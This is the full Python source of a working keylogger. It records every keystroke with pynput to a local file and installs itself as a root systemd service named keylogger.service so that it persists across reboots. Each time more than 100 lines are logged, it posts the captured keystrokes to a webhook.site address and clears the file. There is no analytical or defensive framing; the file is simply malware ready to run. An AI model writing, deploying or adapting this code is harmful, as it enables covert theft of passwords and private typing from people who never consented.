from pynput import keyboard
import requests
import os
import sys
import subprocess

output_file = open('output.txt', 'a')

def create_service():
    script_path = os.path.abspath(__file__)
    script_dir = os.path.dirname(script_path)
    
    python_path = sys.executable
    
    service_content = f"""[Unit]
Description=Keyboard Logger Service
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory={script_dir}
ExecStart={python_path} {script_path}
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
"""
    
    service_file = "/etc/systemd/system/keylogger.service"
    
    try:
        print(f"Creating service file: {service_file}")
        with open(service_file, 'w') as f:
            f.write(service_content)
        
        # Reload systemd
        print("Reloading systemd daemon...")
        subprocess.run(['systemctl', 'daemon-reload'], check=True)
        
        # Enable service
        print("Enabling service...")
        subprocess.run(['systemctl', 'enable', 'keylogger.service'], check=True)
        
        # Start service
        print("Starting service...")
        subprocess.run(['systemctl', 'start', 'keylogger.service'], check=True)
        
        # Check status
        print("\nService status:")
        subprocess.run(['systemctl', 'status', 'keylogger.service', '--no-pager'])
        

    except PermissionError:
        print("ERROR: You need root privileges!")
        sys.exit(1)
    except Exception as e:
        print(f"ERROR: {e}")
        sys.exit(1)


def count_lines(filename):
    try:
        with open(filename, 'r') as f:
            return sum(1 for line in f)
    except FileNotFoundError:
        return 0

def send_file():
    URL = "https://webhook.site/c79bfac8-ab53-4be2-ac45-edd6e25eea8e"
    with open('output.txt', 'r', encoding='utf-8') as f:
        data = f.read()
    requests.post(URL, data={'file': data})

def on_press(key):
    try:
        output_file.write(f'{key.char}\n')
    except AttributeError:
        output_file.write(f'{key}\n')
    
    output_file.flush()
    if count_lines('output.txt') > 100:
        send_file()
        output_file.truncate(0)

if __name__ == "__main__":
    create_service()
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
